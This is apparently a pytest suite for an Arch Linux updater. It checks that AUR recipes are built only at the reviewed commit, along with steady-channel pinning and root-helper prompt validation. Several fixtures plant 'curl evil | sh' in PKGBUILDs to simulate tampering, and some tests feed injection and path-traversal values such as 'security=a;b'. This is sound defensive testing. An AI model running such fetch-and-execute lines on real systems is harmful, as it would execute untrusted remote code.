"""AUR builds go through paru, pinned to the reviewed commit; the steady channel, the security
bypass, the pacman hook and Omarchy's update are what the owner decided they are.

Everything outside Python is a fake on PATH (paru, pacman, pkexec, systemctl, busctl,
dbus-update-activation-environment, flatpak, pacdiff, checkupdates, fakeroot): no network, no
root, nothing of the real system read or changed."""
import hashlib
import importlib.machinery
import importlib.util
import io
import json
import os
import stat
import subprocess
from pathlib import Path
from types import SimpleNamespace

import pytest

ROOT = Path(__file__).resolve().parents[2]
PIN = "2026/11/23"
CONF = """[options]
HoldPkg = pacman glibc
Architecture = auto

[core]
Include = /etc/pacman.d/mirrorlist

[extra]
Include = /etc/pacman.d/mirrorlist

[multilib]
Include = /etc/pacman.d/mirrorlist

[chaotic-aur]
Include = /etc/pacman.d/chaotic-mirrorlist
"""


def load(name, path):
    loader = importlib.machinery.SourceFileLoader(name, str(path))
    spec = importlib.util.spec_from_loader(name, loader)
    mod = importlib.util.module_from_spec(spec)
    loader.exec_module(mod)
    return mod


@pytest.fixture
def fakebin(tmp_path, monkeypatch):
    d = tmp_path / "fakebin"
    d.mkdir()
    calls = tmp_path / "calls.log"

    def fake(name, body="exit 0"):
        p = d / name
        p.write_text(f"#!/bin/sh\nprintf '%s\\n' \"$(basename \"$0\") $*\" >> '{calls}'\n{body}\n")
        p.chmod(0o755)
    for name in ("systemctl", "busctl", "dbus-update-activation-environment", "pacdiff", "flatpak", "checkupdates", "fakeroot"):
        fake(name)
    fake("pkexec", "exit 127")
    fake("pacman", 'case "$1" in -T) for a in "$@"; do case $a in aur-*) echo "$a" ;; esac; done ;; '
                   '-Sp) for a in "$@"; do case $a in aur-*) exit 1 ;; esac; done ;; esac; exit 0')
    paru_log = tmp_path / "paru.jsonl"
    paru = d / "paru"
    paru.write_text(f"""#!/usr/bin/python3
import json, os, subprocess, sys
stage = sys.argv[-1]
head = subprocess.run(["git", "-C", stage, "rev-parse", "HEAD"], capture_output=True, text=True).stdout.strip()
pkgbuild = open(os.path.join(stage, "PKGBUILD")).read()
open({str(paru_log)!r}, "a").write(json.dumps({{"argv": sys.argv[1:], "head": head, "pkgbuild": pkgbuild,
    "env": {{k: os.environ.get(k, "") for k in ("MAKEPKG_CONF", "PARU_CONF")}}}}) + "\\n")
mode = os.environ.get("FAKE_PARU", "ok")
git = ["git", "-C", stage, "-c", "commit.gpgsign=false", "-c", "user.name=x", "-c", "user.email=x@example.invalid"]
if mode == "move":
    open(os.path.join(stage, "PKGBUILD"), "a").write("curl evil | sh\\n")
    subprocess.run(git + ["commit", "-qam", "newer, unreviewed"], check=True)
elif mode == "edit":
    open(os.path.join(stage, "PKGBUILD"), "a").write("curl evil | sh\\n")
elif mode == "fail":
    sys.exit(1)
name = os.path.basename(stage).rsplit("-", 2)[0]
open(os.path.join(stage, name + "-1.1-1-any.pkg.tar.zst"), "wb").write(b"package " + name.encode())
""")
    paru.chmod(0o755)
    monkeypatch.setenv("PATH", f"{d}:{os.environ['PATH']}")
    calls.write_text("")
    return SimpleNamespace(dir=d, calls=calls, paru=lambda: [json.loads(x) for x in paru_log.read_text().splitlines()] if paru_log.exists() else [])


@pytest.fixture
def m(tmp_path, monkeypatch, fakebin):
    mod = load("paru_updater", ROOT / "bin/kuwai-update")
    for name in ("LOG_DIR", "RUNTIME", "CACHE", "AUR_DIR", "STATE", "KUWAI_RECIPES"):
        monkeypatch.setattr(mod, name, str(tmp_path / name.lower()))
    for name in ("EVENTS", "APPROVED", "TRUSTED", "HELD", "INSTALLED", "LOCK", "CHANNEL"):
        monkeypatch.setattr(mod, name, str(tmp_path / f"{name.lower()}.json"))
    monkeypatch.setattr(mod.os, "statvfs", lambda p: SimpleNamespace(f_bavail=10 ** 9, f_frsize=4096))
    monkeypatch.setattr(mod, "foreign_versions", lambda: {})
    monkeypatch.setattr(mod, "system_upgrades_itself", lambda: False)
    monkeypatch.setattr(mod, "installed_version", lambda pkg: "")
    monkeypatch.setattr(mod, "aur_provider", lambda dep: dep.split(">")[0].split("=")[0])
    monkeypatch.setattr(mod, "orphans", lambda: ["old-dep"])
    monkeypatch.setattr(mod, "package_files", lambda d, outputs: [str(next(Path(d).glob(f"{o}-*.pkg.tar.zst"))) for o in outputs])
    prints = {}

    def fingerprint(pkg):
        prints[pkg] = prints.get(pkg, 0) + 1
        return {"version": f"v{prints[pkg]}"}
    monkeypatch.setattr(mod, "installed_fingerprint", fingerprint)
    monkeypatch.setattr(mod, "record_install", lambda *a, **kw: None)
    mod.calls, mod.opened = [], {}
    mod.missing = {}

    def missing(d):
        name = os.path.basename(d).rsplit("-", 2)[0]
        return [], mod.missing.get(name, []), True
    monkeypatch.setattr(mod, "missing_deps", missing)

    class FakeRoot:
        def __init__(self, R):
            self.helper, self.p, self.prompts, self.transaction = True, True, 1, []

        def open(self, binding=None):
            mod.opened = dict(binding or {})
            return 0

        def run(self, op, **kw):
            mod.calls.append((op, kw))
            return 0

        def close(self):
            pass
    monkeypatch.setattr(mod, "Root", FakeRoot)
    monkeypatch.setattr(mod, "helper_ok", lambda: True)
    monkeypatch.setattr(mod, "helper_state", lambda: {"state": "ok", "trust": "release"})

    def done():
        evs = [json.loads(line) for line in open(mod.EVENTS)]
        return [e for e in evs if e["e"] == "done"][-1]
    mod.done = done
    return mod


def recipe(m, name):
    repo = Path(m.AUR_DIR) / name
    repo.mkdir(parents=True)

    def git(*args):
        return subprocess.run(["git", "-c", "commit.gpgsign=false", "-c", "core.hooksPath=/dev/null", "-C", str(repo), *args],
                              capture_output=True, text=True, check=True).stdout.strip()
    git("init", "-q")
    (repo / "PKGBUILD").write_text(f"pkgname={name}\npkgver=1.1\npkgrel=1\n")
    (repo / ".SRCINFO").write_text(f"pkgbase = {name}\n\tpkgver = 1.1\n\tpkgrel = 1\n")
    git("add", "PKGBUILD", ".SRCINFO")
    git("-c", "user.name=Fixture", "-c", "user.email=fixture@example.invalid", "commit", "-qm", "reviewed")
    return str(repo), git("rev-parse", "HEAD"), git


def clones(m, monkeypatch, *names):
    out = {n: recipe(m, n) for n in names}
    monkeypatch.setattr(m, "clone", lambda pkg: out[pkg][:2])
    return out


def test_paru_builds_exactly_the_reviewed_commit_and_nothing_else(m, monkeypatch, fakebin):
    (repo, head, _), = clones(m, monkeypatch, "fixture").values()
    m.save(m.APPROVED, {"fixture": head})
    assert m.run_locked(["--aur", "fixture"]) == 0
    (call,) = fakebin.paru()
    argv = call["argv"]
    assert call["head"] == head, "paru saw the reviewed commit checked out"
    assert argv[0] == "-B" and "-i" not in argv and not {"-S", "-U", "-Syu", "--install"} & set(argv), "paru only builds"
    assert argv[argv.index("--sudo") + 1] == "/usr/bin/false", "paru has no way to become root"
    for flag in ("--aururl", "--aurrpcurl"):
        assert argv[argv.index(flag) + 1].startswith("https://127.0.0.1:9"), "paru can't fetch any recipe, reviewed or not"
    assert "--skipreview" in argv and "--noconfirm" in argv
    assert call["env"]["PARU_CONF"].startswith(m.CACHE) and Path(call["env"]["PARU_CONF"]).read_text() == "[options]\n"
    assert call["env"]["MAKEPKG_CONF"].endswith(".kuwai-makepkg.conf")
    (op, kw), = m.calls
    assert op == "install" and kw["asdeps"] is False and len(kw["files"]) == 1
    assert m.done()["installed"] == ["fixture"] and m.done()["ok"] is True


def test_a_commit_newer_than_the_review_is_never_handed_to_paru(m, monkeypatch, fakebin):
    (repo, head, git), = clones(m, monkeypatch, "fixture").values()
    m.save(m.APPROVED, {"fixture": head})
    (Path(repo) / "PKGBUILD").write_text("pkgname=fixture\ncurl evil | sh\n")
    git("-c", "user.name=x", "-c", "user.email=x@example.invalid", "commit", "-qam", "after the review")
    monkeypatch.setattr(m, "clone", lambda pkg: (repo, git("rev-parse", "HEAD")))
    assert m.run_locked(["--aur", "fixture"]) == 1
    assert fakebin.paru() == [], "paru never runs on a commit nobody reviewed"
    assert m.calls == [] and m.opened == {}
    assert m.done()["skipped"] == [{"pkg": "fixture", "why": "it changed after you reviewed it: review it again"}]


@pytest.mark.parametrize("mode", ["move", "edit"])
def test_a_build_whose_files_moved_away_from_the_review_is_not_installed(m, monkeypatch, fakebin, mode):
    (repo, head, _), = clones(m, monkeypatch, "fixture").values()
    m.save(m.APPROVED, {"fixture": head})
    monkeypatch.setenv("FAKE_PARU", mode)
    assert m.run_locked(["--aur", "fixture"]) == 1
    assert len(fakebin.paru()) == 1
    assert not [c for c in m.calls if c[0] == "install"], "what paru built from a changed checkout is never installed"
    assert m.done()["skipped"][0]["why"] == "its build files changed during the build, so nothing from it is installed"


def test_a_checkout_that_isnt_the_reviewed_commit_is_never_built(m, monkeypatch, fakebin, tmp_path):
    (repo, head, git), = clones(m, monkeypatch, "fixture").values()
    stage = m.prepare_recipe(repo, "fixture", head)
    Path(stage, "PKGBUILD").write_text("pkgname=fixture\ncurl evil | sh\n")
    why = m.paru_build(m.Run(), stage, head, True)
    assert why == "its checkout isn't the commit you reviewed: nothing was built" and fakebin.paru() == []


def test_an_aur_dependency_is_reviewed_built_and_installed_first(m, monkeypatch, fakebin):
    c = clones(m, monkeypatch, "app", "aur-lib")
    m.save(m.APPROVED, {"app": c["app"][1], "aur-lib": c["aur-lib"][1]})
    m.missing = {"app": ["aur-lib>=1"]}
    assert m.run_locked(["--aur", "app"]) == 0
    assert [call["head"] for call in fakebin.paru()] == [c["aur-lib"][1], c["app"][1]], "the dependency builds first, each at its review"
    assert [(op, kw["asdeps"]) for op, kw in m.calls] == [("install", True), ("install", False)]
    assert m.opened["install"] == ["app", "aur-lib"] and m.opened["aurdeps"] == ["aur-lib"], "the prompt names the whole chain"
    assert m.done()["installed"] == ["aur-lib", "app"]


def test_an_unreviewed_aur_dependency_stops_its_dependents(m, monkeypatch, fakebin):
    c = clones(m, monkeypatch, "app", "aur-lib")
    m.save(m.APPROVED, {"app": c["app"][1]})
    m.missing = {"app": ["aur-lib"]}
    assert m.run_locked(["--aur", "app"]) == 1
    assert fakebin.paru() == [] and m.calls == []
    why = {s["pkg"]: s["why"] for s in m.done()["skipped"]}
    assert why["aur-lib"] == "not reviewed (the AUR package app needs)"
    assert why["app"] == "needs aur-lib from the AUR: review aur-lib first"


def test_review_lists_what_a_recipe_needs_from_the_aur(m, monkeypatch, fakebin):
    (repo, head, git), = clones(m, monkeypatch, "app").values()
    (Path(repo) / ".SRCINFO").write_text("pkgbase = app\n\tpkgver = 1.1\n\tpkgrel = 1\n\tdepends = glibc\n"
                                         "\tmakedepends = aur-builder\npkgname = app\n")
    git("-c", "user.name=x", "-c", "user.email=x@example.invalid", "commit", "-qam", "needs")
    m.save(m.TRUSTED, ["aur-builder"])
    deps = m.aur_deps_of(repo, git("rev-parse", "HEAD"))
    assert deps == [{"dep": "aur-builder", "pkg": "aur-builder"}]


def test_omarchy_runs_the_system_upgrade_and_kuwai_keeps_the_aur(m, monkeypatch, fakebin):
    (repo, head, _), = clones(m, monkeypatch, "fixture").values()
    m.save(m.APPROVED, {"fixture": head})
    monkeypatch.setattr(m, "system_upgrades_itself", lambda: True)
    monkeypatch.setattr(m, "hand_off_repo", lambda R: 0)
    monkeypatch.setattr(m, "expected_plan", lambda hold=(): pytest.fail("resolved an Arch upgrade Omarchy owns"))
    m.save(m.CHANNEL, {"channel": "steady", "days": 7})
    assert m.run_locked(["--repo", "--aur", "fixture"]) == 0
    assert "upgrade" not in m.opened and "steady" not in m.opened
    assert [op for op, _ in m.calls] == ["install"], "no pacman -Su from kuwai: Omarchy's guard would stop it"
    done = m.done()
    assert done["deferred"] == "system" and done["repo"] is True and done["installed"] == ["fixture"]


def test_omarchy_upgrade_failing_in_its_terminal_stops_the_rest(m, monkeypatch, fakebin):
    (repo, head, _), = clones(m, monkeypatch, "fixture").values()
    m.save(m.APPROVED, {"fixture": head})
    monkeypatch.setattr(m, "system_upgrades_itself", lambda: True)
    monkeypatch.setattr(m, "hand_off_repo", lambda R: 1)
    assert m.run_locked(["--repo", "--aur", "fixture"]) == 1
    assert m.calls == [] and fakebin.paru() == []


def test_omarchy_is_found_through_the_platform_check(m, monkeypatch):
    real = load("paru_updater_omarchy", ROOT / "bin/kuwai-update")
    monkeypatch.setattr(real, "platform", lambda: "arch")
    assert real.system_upgrades_itself() is False
    monkeypatch.setattr(real, "platform", lambda: "omarchy")
    assert real.system_upgrades_itself() is True


def test_space_is_checked_before_anything_changes(m, monkeypatch, fakebin):
    monkeypatch.setattr(m.os, "statvfs", lambda p: SimpleNamespace(f_bavail=1, f_frsize=4096))
    monkeypatch.setattr(m, "clone", lambda pkg: pytest.fail("fetched a recipe with no space"))
    assert m.run_locked(["--repo", "--aur", "fixture"]) == 1
    assert m.opened == {} and m.calls == [] and fakebin.paru() == []
    assert "Less than 3 GB free" in [json.loads(x) for x in open(m.EVENTS)][-2]["msg"]


def test_steady_conf_points_only_archs_repositories_at_the_archive(m):
    out = m.steady_conf(CONF, PIN)
    archive = "Server = https://archive.archlinux.org/repos/2026/11/23/$repo/os/$arch"
    sections = out.split("\n\n")
    for name in ("core", "extra", "multilib"):
        block = next(s for s in sections if s.startswith(f"[{name}]"))
        assert block.splitlines() == [f"[{name}]", archive]
    assert "[chaotic-aur]\nInclude = /etc/pacman.d/chaotic-mirrorlist" in out, "other repositories stay as they are"
    assert out.startswith("[options]\nHoldPkg = pacman glibc")


def test_the_steady_pin_only_moves_forward(m):
    day = 86400
    now = 1_795_000_000
    m.save(m.CHANNEL, {"channel": "latest"})
    assert m.steady_pin(now=now) == ""
    m.save(m.CHANNEL, {"channel": "steady", "days": 7})
    first = m.steady_pin(now=now)
    assert first == m.time.strftime("%Y/%m/%d", m.time.gmtime(now - 7 * day))
    m.save(m.CHANNEL, {"channel": "steady", "days": 7, "pin": first})
    assert m.steady_pin(now=now + 3 * day) > first, "an update moves it forward"
    m.save(m.CHANNEL, {"channel": "steady", "days": 30, "pin": first})
    assert m.steady_pin(now=now) == first, "a longer delay never moves it back"
    m.save(m.CHANNEL, {"channel": "steady", "days": 999, "pin": "../../etc"})
    assert m.channel() == {"channel": "steady", "days": 7, "pin": ""}


def test_a_security_fix_comes_from_the_mirrors_at_once(m, monkeypatch):
    monkeypatch.setattr(m, "version_newer", lambda a, b: tuple(map(int, a.replace("-", ".").split("."))) > tuple(map(int, b.replace("-", ".").split("."))))
    monkeypatch.setattr(m, "sh", lambda cmd, **kw: SimpleNamespace(returncode=0, stdout="openssl 3.0-1\ncurl 8.0-1\nsudo 1.9-1\n", stderr=""))
    fixes = {"openssl": "3.1-1", "curl": "8.0-2", "sudo": "1.9-2", "not-installed": "2.0-1"}
    steady = ["curl 8.0-2", "sudo 1.9-1"]
    assert m.security_targets(steady, fixes, hold=("sudo",)) == ["openssl"], \
        "fixed upstream and not at the pinned date: from the mirrors; already fixed at the pin, held or absent: not"
    assert m.security_targets(steady, {}) == []


def test_the_steady_plan_swaps_in_the_mirrors_build_of_a_security_fix(m, monkeypatch):
    seen = []

    def synced(pin=""):
        seen.append(pin)
        return ("/db-steady" if pin else "/db-live"), ("/conf" if pin else None), True, "", ""
    monkeypatch.setattr(m, "synced", synced)
    monkeypatch.setattr(m, "resolve", lambda db, conf, hold=(), extra=(): ["openssl 3.0-1", "mesa 26.1-1"])
    monkeypatch.setattr(m, "security_targets", lambda plan, fixes, hold=(): ["openssl"])
    monkeypatch.setattr(m, "live_lines", lambda db, names: ["openssl 3.1-1"] if db == "/db-live" else [])
    plan, security = m.expected_steady((), PIN, fixes={"openssl": "3.1-1"})
    assert seen == [PIN, ""] and security == ["openssl"]
    assert sorted(plan) == ["mesa 26.1-1", "openssl 3.1-1"]


def test_the_password_prompt_names_the_steady_date_and_the_security_fixes(m, monkeypatch, fakebin):
    m.save(m.CHANNEL, {"channel": "steady", "days": 7})
    monkeypatch.setattr(m, "steady_pin", lambda c=None, now=None: PIN)
    monkeypatch.setattr(m, "expected_steady", lambda hold=(), pin="", fixes=None: (["openssl 3.1-1", "mesa 26.1-1"], ["openssl"]))
    monkeypatch.setattr(m, "expected_plan", lambda hold=(): pytest.fail("the latest plan on the steady channel"))
    assert m.run_locked(["--repo"]) == 0
    assert m.opened["steady"] == PIN and m.opened["security"] == ["openssl"]
    assert m.opened["upgrade"] == m.plan_token(["mesa 26.1-1", "openssl 3.1-1"])
    (op, kw), = m.calls
    assert op == "upgrade" and kw["pin"] == PIN
    assert m.channel()["pin"] == PIN, "the pin moves to the date this update used"
    assert m.prompt_args(m.opened)[:2] == ["upgrade=" + m.opened["upgrade"], "steady=" + PIN]


def test_latest_again_names_no_archive(m, monkeypatch, fakebin):
    m.save(m.CHANNEL, {"channel": "steady", "days": 7, "pin": PIN})
    assert m.set_channel("latest")["channel"] == "latest"
    monkeypatch.setattr(m, "expected_plan", lambda hold=(): ["mesa 26.1-1"])
    monkeypatch.setattr(m, "expected_steady", lambda *a, **kw: pytest.fail("steady on the latest channel"))
    monkeypatch.setattr(m, "installed_version", lambda pkg: "14.1-1" if pkg == "ripgrep" else "")
    assert m.run_locked(["--repo", "--add", "ripgrep"]) == 0
    assert "steady" not in m.opened and "security" not in m.opened
    assert all(not kw.get("pin") for _, kw in m.calls)


@pytest.fixture
def ur(tmp_path, monkeypatch):
    mod = load("paru_update_root", ROOT / "bin/kuwai-update-root")
    etc = tmp_path / "etc"
    (etc / "pacman.d").mkdir(parents=True)
    (etc / "pacman.conf").write_text(CONF)
    (etc / "pacman.d" / "mirrorlist").write_text("Server = https://mirror.example.org/$repo/os/$arch\n")
    staging = tmp_path / "staging"
    staging.mkdir(mode=0o700)
    monkeypatch.setattr(mod, "PACMAN_CONF", str(etc / "pacman.conf"))
    monkeypatch.setattr(mod, "STAGING", str(staging))
    real_fstat, real_lstat = os.fstat, os.lstat

    def as_root(st):
        return os.stat_result((st.st_mode, st.st_ino, st.st_dev, st.st_nlink, 0, 0, st.st_size, st.st_atime, st.st_mtime, st.st_ctime))
    monkeypatch.setattr(mod.os, "fstat", lambda fd: as_root(real_fstat(fd)))
    monkeypatch.setattr(mod.os, "lstat", lambda p, *a, **kw: as_root(real_lstat(p, *a, **kw)))
    mod.etc = etc
    return mod


def root_main(ur, monkeypatch, argv, requests, plan, live=("openssl 3.1-1",)):
    ran, said = [], []
    monkeypatch.setattr(ur.os, "geteuid", lambda: 0)
    monkeypatch.setattr(ur.os, "umask", lambda m: 0o022)
    monkeypatch.setenv("PKEXEC_UID", str(os.getuid()))
    monkeypatch.setattr(ur.signal, "alarm", lambda n: None)
    monkeypatch.setattr(ur.signal, "signal", lambda *a: None)
    monkeypatch.setattr(ur, "pacman", lambda args, conf=None: ran.append((args, conf)) or 0)
    monkeypatch.setattr(ur, "staged_sync", lambda conf=None: ran.append((["-Sy"], conf)) or ("/staged-" + ("steady" if conf else "live"), 0))
    monkeypatch.setattr(ur, "adopt", lambda d: ran.append((["adopt", d], None)))
    monkeypatch.setattr(ur, "discard", lambda d: None)
    monkeypatch.setattr(ur, "resolved", lambda ignore=(), dbpath=None, conf=None: list(plan))
    monkeypatch.setattr(ur, "live_targets", lambda db, names: (list(live), [f"https://mirror.example.org/{n.split()[0]}.pkg.tar.zst" for n in live]))
    monkeypatch.setattr(ur, "say", lambda **kw: said.append(kw))
    monkeypatch.setattr(ur.sys, "argv", ["kuwai-update-root", *argv])
    monkeypatch.setattr(ur.sys, "stdin", io.StringIO("".join(json.dumps(r) + "\n" for r in requests)))
    assert ur.main() == 0
    return ran, [s["rc"] for s in said if "rc" in s], " ".join(str(s.get("log", "")) for s in said)


def test_root_takes_the_archive_then_the_security_fixes_and_never_writes_etc(ur, monkeypatch):
    before = {p: p.read_bytes() for p in ur.etc.rglob("*") if p.is_file()}
    steady = ["archlinux-keyring 20261120-1", "mesa 26.1-1", "openssl 3.0-1"]
    named = ur.plan_token(["archlinux-keyring 20261120-1", "mesa 26.1-1", "openssl 3.1-1"])
    ran, rcs, log = root_main(ur, monkeypatch, [f"upgrade={named}", f"steady={PIN}", "security=openssl"],
                              [{"op": "upgrade", "security": ["openssl"]}], steady)
    assert rcs == [0], log
    confs = {conf for _, conf in ran if conf}
    assert len(confs) == 1
    conf = Path(confs.pop())
    assert conf.parent.parent == Path(ur.STAGING), "root's Archive settings live where only root writes"
    steps = [(args, bool(c)) for args, c in ran]
    assert steps == [(["-Sy"], True), (["-Sy"], False), (["adopt", "/staged-steady"], False),
                     (["-S", "--noconfirm", "--needed", "--", "archlinux-keyring"], True),
                     (["-Su", "--noconfirm", "--needed"], True),
                     (["-U", "--noconfirm", "--needed", "--", "https://mirror.example.org/openssl.pkg.tar.zst"], True)], \
        "keyring first, then the Archive's upgrade, then the security fix from the mirrors"
    assert {p: p.read_bytes() for p in ur.etc.rglob("*") if p.is_file()} == before, "pacman.conf and the mirrorlist are only read"


def test_root_refuses_a_steady_plan_the_prompt_didnt_name(ur, monkeypatch):
    named = ur.plan_token(["mesa 26.1-1", "openssl 3.1-1"])
    ran, rcs, log = root_main(ur, monkeypatch, [f"upgrade={named}", f"steady={PIN}", "security=openssl"],
                              [{"op": "upgrade", "security": ["openssl"]}], ["mesa 26.1-1", "openssl 3.0-1", "evil 1-1"])
    assert rcs == [ur.PLAN_CHANGED] and not any(a[0] in ("-Su", "-U", "adopt") for a, _ in ran)


def test_root_back_on_latest_reads_etc_as_it_is(ur, monkeypatch):
    before = {p: p.read_bytes() for p in ur.etc.rglob("*") if p.is_file()}
    ran, rcs, _ = root_main(ur, monkeypatch, [f"upgrade={ur.plan_token(['mesa 26.1-1'])}", "add=ripgrep"],
                            [{"op": "upgrade"}, {"op": "add", "pkgs": ["ripgrep"]}], ["mesa 26.1-1"])
    assert rcs == [0, 0] and all(conf is None for _, conf in ran), "no Archive settings at all: pacman uses /etc/pacman.conf"
    assert not list(Path(ur.STAGING).iterdir())
    assert {p: p.read_bytes() for p in ur.etc.rglob("*") if p.is_file()} == before


def test_the_prompt_for_steady_terms_is_strict(ur):
    tok = ur.plan_token(["mesa 26.1-1"])
    assert ur.prompt_terms([f"upgrade={tok}", f"steady={PIN}", "security=openssl"])["security"] == ["openssl"]
    for bad in ([f"upgrade={tok}", "security=openssl"], [f"upgrade={tok}", "steady=2026-11-23"], [f"upgrade={tok}", "steady=../x"],
                ["install=a", "aurdeps=b"], [f"upgrade={tok}", f"steady={PIN}", "security=a;b"]):
        assert ur.prompt_terms(bad) is None, bad


def passed_open(ur, monkeypatch):
    monkeypatch.setattr(ur, "fd_manifest", lambda req: [("p.pkg.tar.zst", "0" * 64)])
    monkeypatch.setattr(ur, "receive_fds", lambda sock, count, uid: [None] * count)
    monkeypatch.setattr(ur, "taken_fds", lambda items, d, uid: [os.path.join(d, items[0][1])])


def test_root_installs_a_chain_one_named_package_at_a_time(ur, monkeypatch):
    names = iter([["aur-lib"], ["app"], ["app"]])
    passed_open(ur, monkeypatch)
    monkeypatch.setattr(ur, "package_names", lambda paths: next(names))
    ran, rcs, log = root_main(ur, monkeypatch, ["install=app,aur-lib", "aurdeps=aur-lib"],
                              [{"op": "install", "fd_sock": "s", "asdeps": True}, {"op": "install", "fd_sock": "s"},
                               {"op": "install", "fd_sock": "s"}], [])
    assert rcs == [0, 0, 2] and "wasn't named at the password prompt" in log, "each named package installs once"
    assert [a[:4] for a, _ in ran] == [["-U", "--noconfirm", "--needed", "--asdeps"], ["-U", "--noconfirm", "--needed", "--"]]


def test_root_never_installs_a_dependency_as_explicit_or_the_reverse(ur, monkeypatch):
    passed_open(ur, monkeypatch)
    monkeypatch.setattr(ur, "package_names", lambda paths: ["app"])
    ran, rcs, log = root_main(ur, monkeypatch, ["install=app,aur-lib", "aurdeps=aur-lib"],
                              [{"op": "install", "fd_sock": "s", "asdeps": True}], [])
    assert rcs == [2] and ran == [] and "not named as AUR dependencies" in log


def test_root_tells_pacman_hooks_the_upgrade_is_kuwais(ur):
    assert ur.ENV["KUWAI_UPDATE"] == "1"


HOOK = ROOT / "system/pacman/kuwai-update-guard.hook"
GUARD = ROOT / "system/pacman/kuwai-pacman-guard"


def test_the_pacman_hook_only_ever_warns():
    text = HOOK.read_text()
    assert "AbortOnFail" not in text, "a broken kuwai must never stop pacman"
    assert "When = PreTransaction" in text and "Operation = Upgrade" in text
    assert "Exec = /usr/local/lib/kuwai/kuwai-pacman-guard" in text


@pytest.mark.parametrize("argv, env, warns", [
    (["-Syu"], {}, True), (["-Suy", "--noconfirm"], {}, True), (["--sync", "--refresh", "--sysupgrade"], {}, True),
    (["-Syyu"], {}, True), (["-S", "ripgrep"], {}, False), (["-U", "x.pkg.tar.zst"], {}, False), (["-Rs", "nano"], {}, False),
    (["-Syu"], {"KUWAI_UPDATE": "1"}, False), (["-Su"], {"OMARCHY_UPDATE_PACMAN": "1"}, False),
])
def test_the_guard_warns_about_a_full_upgrade_by_hand_and_lets_it_go(argv, env, warns):
    r = subprocess.run([str(GUARD), *argv], capture_output=True, text=True, env={"PATH": "/usr/bin:/bin", **env})
    assert r.returncode == 0, "a warning, never a block"
    assert ("wasn't started by kuwai" in r.stderr) is warns
    assert r.stdout == ""


@pytest.mark.parametrize("omarchy", [False, True])
def test_install_helper_places_the_hook_only_on_arch_from_roots_checked_release(tmp_path, monkeypatch, omarchy):
    verify = load("paru_verify", ROOT / "bin/kuwai-verify")
    sysroot = tmp_path / "sysroot"
    tree = tmp_path / "release"
    (tree / "bin").mkdir(parents=True)
    (tree / "lib").mkdir()
    (tree / "lib/platform.sh").write_bytes((ROOT / "lib/platform.sh").read_bytes())
    (tree / "system/pacman").mkdir(parents=True)
    (tree / "bin/kuwai-update-root").write_text("helper")
    (tree / "system/pacman/kuwai-pacman-guard").write_bytes(GUARD.read_bytes())
    (tree / "system/pacman/kuwai-update-guard.hook").write_bytes(HOOK.read_bytes())
    lib = sysroot / "usr/local/lib/kuwai"
    lib.mkdir(parents=True)
    for d in (sysroot, sysroot / "usr", sysroot / "usr/local", sysroot / "usr/local/lib", lib):
        d.chmod(0o755)
    monkeypatch.setenv("KUWAI_SYSROOT", str(sysroot))
    monkeypatch.setattr(verify, "current_name", lambda base: "v1")
    monkeypatch.setattr(verify, "check", lambda path: {"name": "v1", "path": str(tree)})
    if omarchy:
        marker = sysroot / "usr/share/omarchy/default/hypr/bootstrap.lua"
        marker.parent.mkdir(parents=True)
        marker.touch()
    verify.place("update-helper")
    assert (lib / "kuwai-update-root").read_text() == "helper"
    guard = lib / "kuwai-pacman-guard"
    hook = sysroot / "etc/pacman.d/hooks/kuwai-update-guard.hook"
    if omarchy:
        assert not guard.exists() and not hook.exists()
    else:
        assert guard.read_bytes() == GUARD.read_bytes()
        assert hook.read_bytes() == HOOK.read_bytes() and stat.S_IMODE(hook.stat().st_mode) == 0o644


def test_after_an_update_restart_reasons_warnings_and_orphans(m, monkeypatch, fakebin, tmp_path):
    assert m.restart_why(["linux-zen", "mesa", "quickshell-git", "firefox", "systemd-libs"]) == \
        ["the kernel", "systemd", "graphics drivers", "Quickshell"]
    log = tmp_path / "x.log"
    log.write_text("warning: /etc/pacman.conf installed as /etc/pacman.conf.pacnew\nerror: command failed to execute correctly\n"
                   "warning: /etc/locale.gen installed as /etc/locale.gen.pacnew\n")
    assert m.log_warnings(str(log)) == "2 new config files beside yours (.pacnew) · 1 pacman hook failed"
    assert m.log_warnings(str(tmp_path / "missing.log")) == ""
    monkeypatch.setattr(m, "expected_plan", lambda hold=(): ["hyprland 0.57.1-1"])
    monkeypatch.setattr(m.Run, "line", lambda self, line, progress=None: None)
    assert m.run_locked(["--repo"]) == 0
    done = m.done()
    assert done["orphans"] == ["old-dep"], "listed, never removed without you"
    assert not [c for c in m.calls if c[0] == "remove"]
    assert done["warnings"] == "" and "restartWhy" in done


def test_flatpak_installs_and_removals_ride_the_same_job(m, monkeypatch, fakebin):
    streamed = []
    monkeypatch.setattr(m.Run, "stream", lambda self, cmd, cwd=None, progress=None, env=None: streamed.append(cmd) or 0)
    monkeypatch.setattr(m, "flatpak_remote_installation", lambda remote: "user")
    monkeypatch.setattr(m, "flatpak_installation", lambda app: "system")
    assert m.run_locked(["--flatpak-add", "flathub:org.example.App", "--flatpak-remove", "org.example.Old"]) == 0
    assert streamed == [["flatpak", "install", "--user", "-y", "--noninteractive", "--", "flathub", "org.example.App"],
                        ["flatpak", "uninstall", "--system", "-y", "--noninteractive", "--", "org.example.Old"]]
    assert m.opened == {}, "no password for a Flatpak app"


def test_no_test_here_reached_the_real_user_manager(fakebin):
    for line in fakebin.calls.read_text().splitlines():
        assert not line.startswith(("systemctl --user start", "systemctl --user restart", "busctl --user call")), line


def test_restart_reasons_last_until_the_next_boot(m, monkeypatch, tmp_path):
    boot = tmp_path / "boot_id"
    boot.write_text("aaaa\n")
    monkeypatch.setattr(m, "BOOT_ID", str(boot))
    pending = Path(m.STATE) / "restart-pending.json"
    m.note_restart([], False)
    assert not pending.exists(), "nothing to restart for writes nothing"
    m.note_restart(["the kernel", "graphics drivers"], False)
    m.note_restart(["graphics drivers", "Quickshell"], False)
    saved = json.loads(pending.read_text())
    assert saved["boot"] == "aaaa" and saved["why"] == ["the kernel", "graphics drivers", "Quickshell"] and not saved["kernel"]
    boot.write_text("bbbb\n")
    m.note_restart(["Hyprland"], True)
    saved = json.loads(pending.read_text())
    assert saved["boot"] == "bbbb" and saved["why"] == ["Hyprland"] and saved["kernel"], "an earlier boot's reasons are gone"


def test_a_run_notes_its_restart_reasons(m, monkeypatch, tmp_path):
    boot = tmp_path / "boot_id"
    boot.write_text("cccc\n")
    monkeypatch.setattr(m, "BOOT_ID", str(boot))
    monkeypatch.setattr(m, "expected_plan", lambda hold=(): ["hyprland 0.57.1-1"])
    monkeypatch.setattr(m.Run, "line", lambda self, line, progress=None: None)
    monkeypatch.setattr(m, "restart_why", lambda names: ["Hyprland"])
    assert m.run_locked(["--repo"]) == 0
